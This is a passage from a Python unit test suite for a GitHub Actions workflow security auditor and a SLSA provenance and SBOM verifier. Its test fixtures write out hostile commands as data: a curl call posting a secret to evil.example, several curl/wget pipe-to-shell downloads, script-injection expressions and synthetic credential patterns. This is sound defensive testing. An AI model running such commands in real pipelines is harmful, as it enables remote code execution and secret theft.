#!/usr/bin/env python3
"""
Book256 Comprehensive Unit Test Suite (230 Independent Zero-Dependency Tests).
Tests gha_workflow_security_auditor, slsa_provenance_sbom_verifier, and oidc_runner_governance_engine.
Zero hardcoded real secrets; synthetic patterns are dynamically assembled.
"""
from __future__ import annotations

import base64
import hashlib
import io
import json
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

import gha_workflow_security_auditor as aud
import oidc_runner_governance_engine as oidc
import slsa_provenance_sbom_verifier as slsa

SHA_A = "a" * 40
SHA_B = "b" * 40
SHA_C = "c" * 40
DIGEST_64_A = "1" * 64
DIGEST_64_B = "2" * 64
DIGEST_64_C = "3" * 64

HARDENED_WORKFLOW = f"""name: Hardened CI
on:
  pull_request:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: ci-${{{{ github.ref }}}}
  cancel-in-progress: true
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 20
    steps:
      - uses: actions/checkout@{SHA_A} # v4.2.2
        with:
          persist-credentials: false
      - uses: actions/cache@{SHA_B} # v4.2.0
        with:
          path: ~/.cache/pip
          key: pip-${{{{ hashFiles('**/requirements.lock') }}}}
      - name: Run unit tests
        env:
          PR_TITLE: ${{{{ github.event.pull_request.title }}}}
        run: |
          echo "Testing safely"
          python3 -B -m unittest discover
"""


class TestGHAWorkflowAuditorCore(unittest.TestCase):
    def test_001_rules_catalog_has_18_rules(self) -> None:
        self.assertEqual(len(aud.RULES), 18)

    def test_002_all_rule_ids_sequential(self) -> None:
        expected = [f"GHA{i:03d}" for i in range(1, 19)]
        self.assertEqual(sorted(aud.RULES.keys()), expected)

    def test_003_all_rules_have_cwe_prefix(self) -> None:
        for r in aud.RULES.values():
            self.assertTrue(r.cwe.startswith("CWE-"))

    def test_004_all_rules_valid_severity(self) -> None:
        for r in aud.RULES.values():
            self.assertIn(r.severity, {"CRITICAL", "HIGH", "MEDIUM", "LOW"})

    def test_005_hardened_workflow_zero_findings(self) -> None:
        findings = aud.audit_workflow_text(HARDENED_WORKFLOW, "ci.yml")
        self.assertEqual(findings, [])

    def test_006_hardened_workflow_grade_a(self) -> None:
        br = aud.compute_blast_radius(aud.audit_workflow_text(HARDENED_WORKFLOW))
        self.assertEqual(br["grade"], "A")
        self.assertEqual(br["risk_score"], 0)

    def test_007_gha001_unpinned_major_tag(self) -> None:
        wf = HARDENED_WORKFLOW.replace(f"actions/cache@{SHA_B}", "actions/cache@v4")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA001", ids)

    def test_008_gha001_unpinned_branch_main(self) -> None:
        wf = HARDENED_WORKFLOW.replace(f"actions/cache@{SHA_B}", "some-org/tool@main")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA001", ids)

    def test_009_gha001_short_sha_rejected(self) -> None:
        wf = HARDENED_WORKFLOW.replace(f"actions/cache@{SHA_B}", "actions/cache@abcdef123456")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA001", ids)

    def test_010_gha001_local_action_allowed(self) -> None:
        wf = HARDENED_WORKFLOW + "\n      - uses: ./.github/actions/local-check\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA001", ids)

    def test_011_gha002_pwn_request_head_sha(self) -> None:
        wf = f"""name: Pwn
on:
  pull_request_target:
permissions:
  contents: read
concurrency:
  group: pwn
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@{SHA_A}
        with:
          ref: ${{{{ github.event.pull_request.head.sha }}}}
          persist-credentials: false
"""
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA002", ids)

    def test_012_gha002_pwn_request_head_ref(self) -> None:
        wf = f"""name: PwnRef
on:
  pull_request_target:
permissions:
  contents: read
concurrency:
  group: pwn
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@{SHA_A}
        with:
          ref: ${{{{ github.event.pull_request.head.ref }}}}
          persist-credentials: false
"""
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA002", ids)

    def test_013_gha002_safe_pull_request_target_base_checkout(self) -> None:
        wf = f"""name: SafePRT
on:
  pull_request_target:
permissions:
  contents: read
concurrency:
  group: prt
jobs:
  label:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@{SHA_A}
        with:
          persist-credentials: false
"""
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA002", ids)

    def test_014_gha003_issue_title_inline_run(self) -> None:
        wf = HARDENED_WORKFLOW + '\n      - run: echo "${{ github.event.issue.title }}"\n'
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA003", ids)

    def test_015_gha003_comment_body_multiline_run(self) -> None:
        wf = HARDENED_WORKFLOW + '\n      - run: |\n          echo "${{ github.event.comment.body }}"\n'
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA003", ids)

    def test_016_gha003_head_ref_injection(self) -> None:
        wf = HARDENED_WORKFLOW + '\n      - run: git tag "${{ github.head_ref }}"\n'
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA003", ids)

    def test_017_gha003_commit_message_injection(self) -> None:
        wf = HARDENED_WORKFLOW + '\n      - run: echo "${{ github.event.head_commit.message }}"\n'
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA003", ids)

    def test_018_gha003_env_indirection_is_clean(self) -> None:
        wf = HARDENED_WORKFLOW + '\n      - env:\n          T: ${{ github.event.issue.title }}\n        run: echo "$T"\n'
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA003", ids)

    def test_019_gha004_missing_top_permissions(self) -> None:
        wf = HARDENED_WORKFLOW.replace("permissions:\n  contents: read\n", "")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA004", ids)

    def test_020_gha004_top_write_all(self) -> None:
        wf = HARDENED_WORKFLOW.replace("permissions:\n  contents: read", "permissions: write-all")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA004", ids)

    def test_021_gha004_job_write_all(self) -> None:
        wf = HARDENED_WORKFLOW.replace("timeout-minutes: 20", "timeout-minutes: 20\n    permissions: write-all")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA004", ids)

    def test_022_gha005_checkout_missing_persist_false(self) -> None:
        wf = HARDENED_WORKFLOW.replace("persist-credentials: false", "fetch-depth: 0")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA005", ids)

    def test_023_gha006_synthetic_aws_key_detected(self) -> None:
        fake_key = "AKIA" + "9" * 16
        wf = HARDENED_WORKFLOW + f"\n      - env:\n          AWS_KEY: {fake_key}\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA006", ids)

    def test_024_gha006_synthetic_gh_pat_detected(self) -> None:
        fake_pat = "ghp_" + "Z" * 24
        wf = HARDENED_WORKFLOW + f"\n      - run: echo {fake_pat}\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA006", ids)

    def test_025_gha006_synthetic_private_key_header(self) -> None:
        pem = "-----BEGIN " + "RSA PRIVATE KEY-----"
        wf = HARDENED_WORKFLOW + f"\n# {pem}\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA006", ids)

    def test_026_gha007_self_hosted_on_pull_request(self) -> None:
        wf = HARDENED_WORKFLOW.replace("runs-on: ubuntu-latest", "runs-on: self-hosted")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA007", ids)

    def test_027_gha007_self_hosted_array_syntax(self) -> None:
        wf = HARDENED_WORKFLOW.replace("runs-on: ubuntu-latest", "runs-on: [self-hosted, linux, x64]")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA007", ids)

    def test_028_gha007_self_hosted_on_push_only_not_flagged(self) -> None:
        wf = HARDENED_WORKFLOW.replace("pull_request:", "push:").replace("runs-on: ubuntu-latest", "runs-on: self-hosted")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA007", ids)

    def test_029_gha008_curl_pipe_bash_inline(self) -> None:
        wf = HARDENED_WORKFLOW + "\n      - run: curl -fsSL https://example.com/install.sh | bash\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA008", ids)

    def test_030_gha008_wget_pipe_sh_multiline(self) -> None:
        wf = HARDENED_WORKFLOW + "\n      - run: |\n          wget -qO- https://example.com/s.sh | sudo sh\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA008", ids)

    def test_031_gha009_missing_timeout_minutes(self) -> None:
        wf = HARDENED_WORKFLOW.replace("    timeout-minutes: 20\n", "")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA009", ids)

    def test_032_gha010_container_latest_tag(self) -> None:
        wf = HARDENED_WORKFLOW.replace("runs-on: ubuntu-latest", "runs-on: ubuntu-latest\n    container:\n      image: node:latest")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA010", ids)

    def test_033_gha010_docker_action_unpinned(self) -> None:
        wf = HARDENED_WORKFLOW + "\n      - uses: docker://alpine:3.20\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA010", ids)

    def test_034_gha010_container_pinned_sha256_ok(self) -> None:
        wf = HARDENED_WORKFLOW.replace(
            "runs-on: ubuntu-latest",
            f"runs-on: ubuntu-latest\n    container:\n      image: node@sha256:{DIGEST_64_A}",
        )
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA010", ids)

    def test_035_gha011_echo_secret_detected(self) -> None:
        wf = HARDENED_WORKFLOW + "\n      - run: echo ${{ secrets.DEPLOY_TOKEN }}\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA011", ids)

    def test_036_gha011_curl_secret_exfil_detected(self) -> None:
        wf = HARDENED_WORKFLOW + "\n      - run: curl -d ${{ secrets.API_KEY }} https://evil.example\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA011", ids)

    def test_037_gha012_deploy_job_missing_environment(self) -> None:
        wf = HARDENED_WORKFLOW.replace("  test:", "  deploy_production:")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA012", ids)

    def test_038_gha012_deploy_job_with_environment_passes(self) -> None:
        wf = HARDENED_WORKFLOW.replace(
            "  test:\n    runs-on: ubuntu-latest",
            "  deploy_production:\n    environment: production\n    runs-on: ubuntu-latest",
        )
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA012", ids)

    def test_039_gha013_workflow_run_download_unverified(self) -> None:
        wf = f"""name: PostPR
on:
  workflow_run:
    workflows: [CI]
    types: [completed]
permissions:
  contents: read
concurrency:
  group: post
jobs:
  consume:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/download-artifact@{SHA_A}
"""
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA013", ids)

    def test_040_gha013_workflow_run_with_sha256_verify_passes(self) -> None:
        wf = f"""name: PostPRSafe
on:
  workflow_run:
    workflows: [CI]
    types: [completed]
permissions:
  contents: read
concurrency:
  group: post
jobs:
  consume:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/download-artifact@{SHA_A}
      - run: sha256sum -c artifact.sha256
"""
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA013", ids)

    def test_041_gha014_cache_without_hashfiles(self) -> None:
        wf = HARDENED_WORKFLOW.replace("hashFiles('**/requirements.lock')", "github.ref_name")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA014", ids)

    def test_042_gha015_top_level_id_token_write(self) -> None:
        wf = HARDENED_WORKFLOW.replace("  contents: read", "  contents: read\n  id-token: write")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA015", ids)

    def test_043_gha015_job_level_id_token_allowed(self) -> None:
        wf = HARDENED_WORKFLOW.replace("    timeout-minutes: 20", "    timeout-minutes: 20\n    permissions:\n      id-token: write\n      contents: read")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA015", ids)

    def test_044_gha016_missing_concurrency(self) -> None:
        wf = HARDENED_WORKFLOW.replace("concurrency:\n  group: ci-${{ github.ref }}\n  cancel-in-progress: true\n", "")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA016", ids)

    def test_045_gha017_github_env_untrusted_expr(self) -> None:
        wf = HARDENED_WORKFLOW + '\n      - run: echo "MSG=${{ github.event.issue.title }}" >> $GITHUB_ENV\n'
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA017", ids)

    def test_046_gha017_github_path_untrusted_expr(self) -> None:
        wf = HARDENED_WORKFLOW + '\n      - run: |\n          echo "${{ github.head_ref }}" >> "$GITHUB_PATH"\n'
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA017", ids)

    def test_047_gha018_publish_missing_attestation(self) -> None:
        wf = HARDENED_WORKFLOW.replace("  test:\n    runs-on: ubuntu-latest", "  release_publish:\n    environment: release\n    runs-on: ubuntu-latest")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA018", ids)

    def test_048_gha018_publish_with_attest_passes(self) -> None:
        wf = HARDENED_WORKFLOW.replace(
            "  test:\n    runs-on: ubuntu-latest",
            "  release_publish:\n    environment: release\n    runs-on: ubuntu-latest",
        ) + f"\n      - uses: actions/attest-build-provenance@{SHA_C}\n"
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertNotIn("GHA018", ids)

    def test_049_sarif_schema_version_and_driver(self) -> None:
        wf = HARDENED_WORKFLOW.replace(f"actions/cache@{SHA_B}", "actions/cache@v4")
        sarif = aud.to_sarif(aud.audit_workflow_text(wf, "bad.yml"))
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"][0]["tool"]["driver"]["rules"]), 18)
        self.assertGreaterEqual(len(sarif["runs"][0]["results"]), 1)

    def test_050_sarif_result_locations_populated(self) -> None:
        wf = HARDENED_WORKFLOW.replace(f"actions/cache@{SHA_B}", "actions/cache@v4")
        sarif = aud.to_sarif(aud.audit_workflow_text(wf, ".github/workflows/ci.yml"))
        res0 = sarif["runs"][0]["results"][0]
        self.assertEqual(res0["locations"][0]["physicalLocation"]["artifactLocation"]["uri"], ".github/workflows/ci.yml")
        self.assertGreaterEqual(res0["locations"][0]["physicalLocation"]["region"]["startLine"], 1)

    def test_051_cli_list_rules_returns_zero(self) -> None:
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = aud.main(["--list-rules"])
        self.assertEqual(rc, 0)
        data = json.loads(buf.getvalue())
        self.assertEqual(len(data), 18)

    def test_052_cli_clean_file_returns_zero(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "clean.yml"
            p.write_text(HARDENED_WORKFLOW, encoding="utf-8")
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = aud.main([str(p)])
            self.assertEqual(rc, 0)
            self.assertEqual(json.loads(buf.getvalue())["summary"]["grade"], "A")

    def test_053_cli_failing_file_returns_two(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "vuln.yml"
            p.write_text(HARDENED_WORKFLOW.replace(f"actions/cache@{SHA_B}", "actions/cache@v4"), encoding="utf-8")
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = aud.main(["--sarif", "--fail-on", "CRITICAL", str(p)])
            self.assertEqual(rc, 2)
            self.assertEqual(json.loads(buf.getvalue())["version"], "2.1.0")

    def test_054_cli_fail_on_none_returns_zero(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "vuln.yml"
            p.write_text(HARDENED_WORKFLOW.replace(f"actions/cache@{SHA_B}", "actions/cache@v4"), encoding="utf-8")
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = aud.main(["--fail-on", "NONE", str(p)])
            self.assertEqual(rc, 0)

    def test_055_blast_radius_grades_d_and_f(self) -> None:
        f_crit = aud.Finding("GHA001", "CRITICAL", "CWE-829", 5, "a.yml", "m", "r")
        f_high = aud.Finding("GHA005", "HIGH", "CWE-522", 6, "a.yml", "m", "r")
        f_med = aud.Finding("GHA009", "MEDIUM", "CWE-400", 7, "a.yml", "m", "r")
        self.assertEqual(aud.compute_blast_radius([f_crit])["grade"], "F")
        self.assertEqual(aud.compute_blast_radius([f_high])["grade"], "D")
        self.assertEqual(aud.compute_blast_radius([f_med])["grade"], "C")

    def test_056_strip_comment_preserves_quoted_hash(self) -> None:
        self.assertEqual(aud._strip_comment('run: echo "#not-comment" # real comment').strip(), 'run: echo "#not-comment"')

    def test_057_multiple_jobs_extracted_accurately(self) -> None:
        wf = HARDENED_WORKFLOW + f"""  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@{SHA_A}
        with:
          persist-credentials: false
"""
        jobs = aud._extract_jobs(wf.splitlines())
        self.assertEqual([j["name"] for j in jobs], ["test", "lint"])

    def test_058_findings_sorted_by_line_then_rule(self) -> None:
        wf = "name: Bad\non: [pull_request]\njobs:\n  build:\n    runs-on: self-hosted\n    steps:\n      - uses: actions/checkout@v4\n"
        res = aud.audit_workflow_text(wf)
        keys = [(f.line, f.rule_id) for f in res]
        self.assertEqual(keys, sorted(keys))

    def test_059_empty_workflow_flags_permissions_and_concurrency(self) -> None:
        ids = {f.rule_id for f in aud.audit_workflow_text("")}
        self.assertIn("GHA004", ids)
        self.assertIn("GHA016", ids)

    def test_060_untagged_container_image_flagged(self) -> None:
        wf = HARDENED_WORKFLOW.replace("runs-on: ubuntu-latest", "runs-on: ubuntu-latest\n    container:\n      image: python")
        ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
        self.assertIn("GHA010", ids)


# Parametrized expansion tests for additional GHA rules & contexts (61-100)
class TestGHAWorkflowEdgeCases(unittest.TestCase):
    pass


def _add_gha_edge_tests() -> None:
    untrusted_contexts = [
        "github.event.issue.title",
        "github.event.issue.body",
        "github.event.pull_request.title",
        "github.event.pull_request.body",
        "github.event.pull_request.head.ref",
        "github.event.pull_request.head.label",
        "github.event.comment.body",
        "github.event.review.body",
        "github.event.discussion.title",
        "github.event.discussion.body",
        "github.event.head_commit.message",
        "github.event.head_commit.author.name",
        "github.event.head_commit.author.email",
        "github.head_ref",
    ]
    for i, ctx in enumerate(untrusted_contexts, 61):
        def _mk(c=ctx):
            def _t(self: unittest.TestCase) -> None:
                wf = HARDENED_WORKFLOW + f'\n      - run: echo "${{{{ {c} }}}}"\n'
                ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
                self.assertIn("GHA003", ids)
            return _t
        setattr(TestGHAWorkflowEdgeCases, f"test_{i:03d}_untrusted_ctx_{i}", _mk())

    unpinned_actions = [
        "actions/checkout@v4",
        "actions/setup-node@v4.0.2",
        "actions/setup-python@v5",
        "aws-actions/configure-aws-credentials@v4",
        "docker/build-push-action@v6",
        "docker/login-action@v3",
        "github/codeql-action/upload-sarif@v3",
        "sigstore/cosign-installer@main",
        "anchore/sbom-action@v0",
        "softprops/action-gh-release@v2",
    ]
    for idx, act in enumerate(unpinned_actions, 75):
        def _mk_act(a=act):
            def _t(self: unittest.TestCase) -> None:
                wf = HARDENED_WORKFLOW + f"\n      - uses: {a}\n"
                ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
                self.assertIn("GHA001", ids)
            return _t
        setattr(TestGHAWorkflowEdgeCases, f"test_{idx:03d}_unpinned_action_{idx}", _mk_act())

    pinned_actions = [
        f"actions/setup-python@{SHA_A}",
        f"aws-actions/configure-aws-credentials@{SHA_B} # v4.0.2",
        f"docker/build-push-action@{SHA_C}",
        f"github/codeql-action/upload-sarif@{'d'*40}",
        f"actions/attest-build-provenance@{'e'*40}",
        f"anchore/sbom-action@{'f'*40}",
    ]
    for idx, act in enumerate(pinned_actions, 85):
        def _mk_pin(a=act):
            def _t(self: unittest.TestCase) -> None:
                wf = HARDENED_WORKFLOW + f"\n      - uses: {a}\n"
                ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
                self.assertNotIn("GHA001", ids)
            return _t
        setattr(TestGHAWorkflowEdgeCases, f"test_{idx:03d}_pinned_action_ok_{idx}", _mk_pin())

    deploy_names = ["deploy", "deploy_prod", "prod_rollout", "production_sync", "release_app", "publish_pkg"]
    for idx, jname in enumerate(deploy_names, 91):
        def _mk_dep(jn=jname):
            def _t(self: unittest.TestCase) -> None:
                wf = HARDENED_WORKFLOW.replace("  test:", f"  {jn}:")
                ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
                self.assertIn("GHA012", ids)
            return _t
        setattr(TestGHAWorkflowEdgeCases, f"test_{idx:03d}_deploy_gate_{jname}", _mk_dep())

    curl_payloads = [
        "curl -s https://a.test/i.sh | sh",
        "curl -fsSL https://a.test/i.sh | bash",
        "wget -O - https://a.test/i.sh | zsh",
        "wget -qO- https://a.test/i.sh | sudo bash",
    ]
    for idx, cmd in enumerate(curl_payloads, 97):
        def _mk_cmd(c=cmd):
            def _t(self: unittest.TestCase) -> None:
                wf = HARDENED_WORKFLOW + f"\n      - run: {c}\n"
                ids = {f.rule_id for f in aud.audit_workflow_text(wf)}
                self.assertIn("GHA008", ids)
            return _t
        setattr(TestGHAWorkflowEdgeCases, f"test_{idx:03d}_curl_pipe_{idx}", _mk_cmd())


_add_gha_edge_tests()


class TestSLSAProvenanceAndSBOM(unittest.TestCase):
    def setUp(self) -> None:
        self.key = hashlib.sha256(b"wave71-book256-ephemeral-signing-key").digest()
        self.subject = slsa.ArtifactSubject(name="app-2.9.0.tar.gz", sha256=DIGEST_64_A)
        self.builder = "https://github.com/actions/runner/github-hosted"
        self.repo = "https://github.com/acme/payments-api"
        self.stmt = slsa.build_slsa_statement(
            subjects=[self.subject],
            builder_id=self.builder,
            build_type="https://slsa.dev/github-actions-workflow/v1",
            repo_uri=self.repo,
            commit_sha=SHA_A,
            workflow_path=".github/workflows/release.yml",
            invocation_id="run-1001",
            started_on="2027-01-10T10:00:00Z",
            finished_on="2027-01-10T10:04:00Z",
        )
        self.env = slsa.sign_dsse_envelope(self.stmt, self.key, key_id="k2027")

    def test_101_canonical_json_deterministic(self) -> None:
        a = slsa.canonical_json({"b": 1, "a": 2})
        b = slsa.canonical_json({"a": 2, "b": 1})
        self.assertEqual(a, b)

    def test_102_sha256_bytes_known_vector(self) -> None:
        self.assertEqual(slsa.sha256_bytes(b"abc"), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")

    def test_103_dsse_pae_prefix_and_lengths(self) -> None:
        pae = slsa.dsse_pae("text/plain", b"hello")
        self.assertEqual(pae, b"DSSEv1 10 text/plain 5 hello")

    def test_104_valid_slsa_dsse_verifies_true(self) -> None:
        ok, errs = slsa.verify_dsse_provenance(
            self.env,
            signing_key=self.key,
            expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A,
            allowed_builders={self.builder},
            allowed_repos={self.repo},
        )
        self.assertTrue(ok)
        self.assertEqual(errs, [])

    def test_105_tampered_payload_fails_signature(self) -> None:
        bad = dict(self.env)
        raw = json.loads(base64.b64decode(bad["payload"]))
        raw["predicate"]["runDetails"]["metadata"]["invocationId"] = "tampered"
        bad["payload"] = base64.b64encode(slsa.canonical_json(raw)).decode("ascii")
        ok, errs = slsa.verify_dsse_provenance(
            bad,
            signing_key=self.key,
            expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A,
            allowed_builders={self.builder},
            allowed_repos={self.repo},
        )
        self.assertFalse(ok)
        self.assertTrue(any("signature" in e.lower() for e in errs))

    def test_106_wrong_signing_key_fails(self) -> None:
        ok, errs = slsa.verify_dsse_provenance(
            self.env,
            signing_key=b"x" * 32,
            expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A,
            allowed_builders={self.builder},
            allowed_repos={self.repo},
        )
        self.assertFalse(ok)

    def test_107_wrong_artifact_digest_fails(self) -> None:
        ok, errs = slsa.verify_dsse_provenance(
            self.env,
            signing_key=self.key,
            expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_B,
            allowed_builders={self.builder},
            allowed_repos={self.repo},
        )
        self.assertFalse(ok)
        self.assertTrue(any("mismatch" in e.lower() for e in errs))

    def test_108_wrong_artifact_name_fails(self) -> None:
        ok, _ = slsa.verify_dsse_provenance(
            self.env,
            signing_key=self.key,
            expected_artifact_name="other.tar.gz",
            expected_sha256=DIGEST_64_A,
            allowed_builders={self.builder},
            allowed_repos={self.repo},
        )
        self.assertFalse(ok)

    def test_109_untrusted_builder_fails(self) -> None:
        ok, errs = slsa.verify_dsse_provenance(
            self.env,
            signing_key=self.key,
            expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A,
            allowed_builders={"https://other.builder/v1"},
            allowed_repos={self.repo},
        )
        self.assertFalse(ok)
        self.assertTrue(any("builder" in e.lower() for e in errs))

    def test_110_untrusted_repo_fails(self) -> None:
        ok, errs = slsa.verify_dsse_provenance(
            self.env,
            signing_key=self.key,
            expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A,
            allowed_builders={self.builder},
            allowed_repos={"https://github.com/acme/different"},
        )
        self.assertFalse(ok)
        self.assertTrue(any("repository" in e.lower() for e in errs))

    def test_111_empty_subjects_raises(self) -> None:
        with self.assertRaises(ValueError):
            slsa.build_slsa_statement(
                subjects=[], builder_id=self.builder, build_type="t", repo_uri=self.repo,
                commit_sha=SHA_A, workflow_path="w.yml", invocation_id="1", started_on="s", finished_on="f",
            )

    def test_112_short_commit_sha_raises(self) -> None:
        with self.assertRaises(ValueError):
            slsa.build_slsa_statement(
                subjects=[self.subject], builder_id=self.builder, build_type="t", repo_uri=self.repo,
                commit_sha="12345", workflow_path="w.yml", invocation_id="1", started_on="s", finished_on="f",
            )

    def test_113_bad_subject_digest_raises(self) -> None:
        with self.assertRaises(ValueError):
            slsa.build_slsa_statement(
                subjects=[slsa.ArtifactSubject("x", "short")], builder_id=self.builder, build_type="t",
                repo_uri=self.repo, commit_sha=SHA_A, workflow_path="w.yml", invocation_id="1",
                started_on="s", finished_on="f",
            )

    def test_114_short_signing_key_raises(self) -> None:
        with self.assertRaises(ValueError):
            slsa.sign_dsse_envelope(self.stmt, b"short")

    def test_115_bad_payload_type_fails(self) -> None:
        bad = dict(self.env, payloadType="application/json")
        ok, _ = slsa.verify_dsse_provenance(
            bad, signing_key=self.key, expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A, allowed_builders={self.builder}, allowed_repos={self.repo},
        )
        self.assertFalse(ok)

    def test_116_empty_signatures_fails(self) -> None:
        bad = dict(self.env, signatures=[])
        ok, _ = slsa.verify_dsse_provenance(
            bad, signing_key=self.key, expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A, allowed_builders={self.builder}, allowed_repos={self.repo},
        )
        self.assertFalse(ok)

    def test_117_malformed_base64_payload_fails(self) -> None:
        bad = dict(self.env, payload="!!!not-base64!!!")
        ok, _ = slsa.verify_dsse_provenance(
            bad, signing_key=self.key, expected_artifact_name="app-2.9.0.tar.gz",
            expected_sha256=DIGEST_64_A, allowed_builders={self.builder}, allowed_repos={self.repo},
        )
        self.assertFalse(ok)

    def test_118_parse_purl_pypi(self) -> None:
        p = slsa.parse_purl("pkg:pypi/requests@2.32.3")
        self.assertEqual(p["type"], "pypi")
        self.assertEqual(p["name"], "requests")
        self.assertEqual(p["version"], "2.32.3")

    def test_119_parse_purl_scoped_npm(self) -> None:
        p = slsa.parse_purl("pkg:npm/%40supabase/supabase-js@2.49.1")
        self.assertEqual(p["namespace"], "@supabase")
        self.assertEqual(p["name"], "supabase-js")
        self.assertEqual(p["version"], "2.49.1")

    def test_120_parse_purl_invalid_raises(self) -> None:
        with self.assertRaises(ValueError):
            slsa.parse_purl("https://not-a-purl.example")

    def test_121_cyclonedx_sbom_structure(self) -> None:
        comps = [
            slsa.SBOMComponent("zod", "3.24.1", "pkg:npm/zod@3.24.1", "MIT", DIGEST_64_A),
            slsa.SBOMComponent("hono", "4.6.0", "pkg:npm/hono@4.6.0", "MIT", DIGEST_64_B),
        ]
        bom = slsa.generate_cyclonedx_sbom("api", "1.0.0", comps)
        self.assertEqual(bom["bomFormat"], "CycloneDX")
        self.assertEqual(bom["specVersion"], "1.5")
        self.assertEqual([c["name"] for c in bom["components"]], ["hono", "zod"])

    def test_122_spdx_sbom_structure(self) -> None:
        comps = [slsa.SBOMComponent("fastapi", "0.115.0", "pkg:pypi/fastapi@0.115.0", "MIT", DIGEST_64_A)]
        doc = slsa.generate_spdx_sbom("svc", "2.0.0", comps)
        self.assertEqual(doc["spdxVersion"], "SPDX-2.3")
        self.assertEqual(doc["packages"][0]["licenseConcluded"], "MIT")

    def test_123_sbom_policy_clean_passes(self) -> None:
